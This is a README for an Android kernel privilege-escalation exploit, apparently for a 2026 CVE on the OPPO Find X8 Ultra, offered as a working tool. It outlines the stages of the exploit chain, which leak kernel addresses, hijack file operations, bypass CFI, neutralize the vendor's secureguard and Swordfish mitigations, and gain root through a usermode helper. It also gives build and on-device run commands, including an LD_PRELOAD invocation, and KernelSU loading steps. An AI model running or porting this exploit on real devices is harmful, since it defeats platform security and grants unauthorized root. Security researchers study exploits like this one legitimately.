# GhostLock for PKJ110

English | [中文](README_CN.md)

CVE-2026-43499 exploit for the OPPO Find X8 Ultra.

| | |
|---|---|
| Device | OPPO Find X8 Ultra (PKJ110) |
| SoC | Snapdragon 8 Elite (SM8750) |
| Kernel | `6.6.89-android15-8-gf4dc45704e54-abogki446052083-4k` |
| Firmware | `PKJ110_16.0.3.500(CN01)` |

Only tested on the exact kernel and firmware above. The offsets and the
secureguard/Swordfish neutralization are tied to this build — on anything
else it just crashes. If you're porting to another device, expect to redo
most of `src/targets/` from scratch.

## Exploit chain

```
1/7 KASLR leak      pselect + boot_id (nfnetlink logger pointer)
2/7 kernel page     skb spray, fake waiter/task/fops page
3/7 FOPS hijack     PI-walk stack left-write: *ashmem_misc.fops = fake_fops
4/7 CFI verify      open ashmem through fake fops; restore misc.fops;
                    repair boot_id / loggers[1] render slot
 ├ 5/7 pipe phys-RW splice/page_cache read-write of physmap/slab
 ├ 6/7 secureguard  zero oplus_secure_guard_new kprobe handlers
 └ 7/7 UMH root     fake work_struct → system_unbound_wq; kernel forks
                    the root script (no setuid/setenforce syscall)
                    fallback: cred patch
                    then: Swordfish watcher clears mitigation props
```

If UMH fails it falls back to cred patching, but on this device UMH has
been reliable, so the fallback path is mostly untested.

## Build

NDK r27d (or newer), clang, aarch64-linux-android35. The NDK location is
read from the environment, so the scripts are not tied to one machine:

```bash
export ANDROID_NDK_HOME=/path/to/android-ndk-r27d   # or NDK_ROOT / NDK

_rebuild.bat          # Windows
python _build.py      # cross-platform
```

`_build_once.bat` is a thin alias for `_rebuild.bat`.

Output: `build/oppo-findx8ultra/bin/preload.so`

Verify the build (checks that no exit path can fire inside the kernel dirty
window, which is what the boot_id-damage class of bug came from):

```bash
python _verify_build.py     # exit 0 = BUILD-CHECK PASS
```

## Run

The launcher is `tools/start.sh`, run **on the device** (nothing else needs
to be on the host beyond `adb push`):

```bash
adb push build/oppo-findx8ultra/bin/preload.so /data/local/tmp/gl-aso.so
adb push tools/start.sh /data/local/tmp/start.sh
adb shell
# after a reboot, waiting for uptime >= 3 min improves the success rate
cd /data/local/tmp && sh start.sh 1
```

`start.sh` snapshots `/proc/sys/kernel/random/boot_id` before the run and
re-checks it afterwards, because a slide-stage failure can leave the boot_id
buffer holding kernel-pointer bytes, which crashes apps until the next
reboot. It tells you whether the value is intact, whether a restore target
exists, and what to do — **read that verdict before deleting `su`/`ksud`**,
because repair needs a live root session.

Running the payload by hand, if you prefer:

```bash
cd /data/local/tmp
GHOSTLOCK_MAGICA=1 LD_PRELOAD=./gl-aso.so timeout 115 /system/bin/true
```


Without `DEBUG=1` it only prints the per-step markers and the final
verdict (`ROOT 成功` / `ROOT 失败`). With it, the full diagnostic log.

Success looks like:

```
【7/7 获取ROOT】成功
```
and then `su -c id` printing `uid=0(root) context=u:r:ksu:s0`.

Debug env vars (leak experiments, no root): `GHOSTLOCK_SLIDE_ONLY`,
`GHOSTLOCK_BOOT_ID_LEAK_ONLY`, `GHOSTLOCK_FOPS_PI_ONLY`,
`GHOSTLOCK_KERNELSNITCH_ONLY`, `GHOSTLOCK_FOPS_DRYRUN`,
`GHOSTLOCK_FORCE_KASLR_BASE`.

## KernelSU

The Magica load path in `src/magica.c` is aligned with upstream
[KernelSU](https://github.com/tiann/KernelSU) v3.3.2 (`ksud late-load`,
`init_module` + vermagic repair). The v3.3.2 module is built for
`android15-6.6` but a different sublevel than this device, so the loader
repairs the vermagic on the fly.

`kernelsu.ko` / `ksud` are not part of this repo — grab them from the
KernelSU v3.3.2 release:

| Asset | Size | SHA256 |
|---|---|---|
| `lkm-aarch64-android15-6.6_kernelsu.ko` | 387560 | `37f33047c4574ecf376757897a1abc043bc1525344c259b5b865d37c7e2accb3` |
| `ksud-aarch64-linux-android` | 6976520 | `6f8bea8ebd31517fa78b0f49855d2eec1505d4bc9891fc1e565d760a3d12833c` |

Two ways to load it:

1. **ksud late-load** (what the UMH root script does): put `ksud` somewhere
   on the device and let the script exec
   `ksud late-load --package-name me.weishu.kernelsu --allow-shell`.
2. **direct in-memory load** (fallback): push the `.ko` to
   `/data/local/tmp/kernelsu.ko` and let `magica.c` call `init_module`
   itself (env `GHOSTLOCK_MAGICA_MODULE` overrides the path,
   `KSU_KMI` overrides the KMI, default `android15-6.6`).

See `docs/ksu-artifacts.md` and `docs/ksu-sync-v3.3.2.md`.

## Layout

```
src/main.c            exploit entry, step chain, verdicts
src/slide.c           KASLR leak (pselect / boot_id)
src/fops.c            FOPS hijack, CFI stage, child-root install
src/pipe.c            pipe-based physical read/write
src/secureguard.c     oplus_secure_guard_new neutralization
src/umh_root.c        UMH root injection + Swordfish watcher
src/root.c            fallback cred-patch + magica stages
src/magica.c          KernelSU load / props / soft reboot
src/preload.c         LD_PRELOAD constructor
src/targets/          device-specific offsets (PKJ110)
src/kernelsnitch/     leak primitives (from upstream)
build/                prebuilt artifacts
docs/                 KernelSU provenance + sync notes
tools/start.sh        on-device launcher + boot_id health gate
tests/                host-side unit harnesses (parser/stream logic)
```

## Safety notes

This exploit overwrites kernel state. Two things are worth knowing before
running it:

- **`su` is not persistent, by design.** On a device with a locked
  bootloader, persistence turns a recoverable state into an irreversible
  one. Root exists only for the lifetime of the run; after a reboot it is
  gone. That is the intended behaviour, not a bug.
- **Check `boot_id` before deleting `su`/`ksud`.** A failed slide stage can
  leave `/proc/sys/kernel/random/boot_id` holding kernel-pointer bytes,
  which makes apps crash until reboot. Repair goes through the live root
  session, so cleanup must come *after* the health check. `tools/start.sh`
  enforces that order and prints the verdict.

## Thanks

- [JoinChang/ghostlock-oneplus](https://github.com/joinchang/ghostlock-oneplus) —
  the GhostLock exploit this is based on. The fops hijack, pipe physrw,
  UMH root path and kernelsnitch utils all come from this tree.
- [NebuSec/CyberMeowfia](https://github.com/NebuSec/CyberMeowfia) —
  the original GhostLock research (IonStack writeups).

## Note

Most of the work is done with the help of AI.

For authorized security research only, on devices you own. The author
takes no responsibility for misuse.
